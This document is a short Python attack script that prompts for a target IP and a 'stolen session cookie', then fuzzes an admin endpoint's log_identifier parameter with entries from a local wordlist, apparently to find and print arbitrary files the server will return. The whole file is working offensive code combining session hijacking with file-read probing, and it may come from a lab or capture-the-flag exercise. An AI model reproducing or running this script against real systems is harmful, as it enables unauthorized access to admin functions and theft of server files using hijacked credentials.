from urllib.parse import urlparse, urlencode 
from urllib.request import Request, urlopen
from urllib.error import HTTPError  
import colorama
from colorama import Fore, Style, Back

colorama.init(autoreset=True)
def url_construct(ip,stolen_cookie):
    headers = {

        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Cookie': stolen_cookie,
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101'
    }
    with open("/home/gangana/Desktop/python/urlib_library/wordlist.txt","r") as f:
        for line in f:
            payload = str(line.strip())
            try:
                url = f"http://{ip}/admin/get_system_log?log_identifier={payload}"
                print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Checking: {Fore.YELLOW}{payload}")
                parsed_url = urlparse(url)
                print(f"[INFO] Checking URL: {url}")
                
               
                obj = Request(url, headers=headers)
                response = urlopen(obj)
                if response.getcode() == 200:
                    data = response.read().decode("utf-8")
                    print("="*80)
                    print(f"{Fore.GREEN}🎯 SUCCESS! File found: {Fore.WHITE}{Back.GREEN}{payload}{Style.RESET_ALL}")
                    print(data)
                    print("="*80)
           
            except HTTPError as e:
                print(f"[ERROR] HTTP Error: {e.code} for url: {url} reason: {e.reason}")
            except Exception as e1:
                print(f"[ERROR] An unexpected error occurred: {e1}")
            except KeyboardInterrupt:
                print("\n[INFO] Exiting...")
                break
             
if __name__ == "__main__":
    ip = input("Enter the target IP address:port ")
    session_cookie = input("Enter the stolen session cookie value: ")
    url_construct(ip, session_cookie)
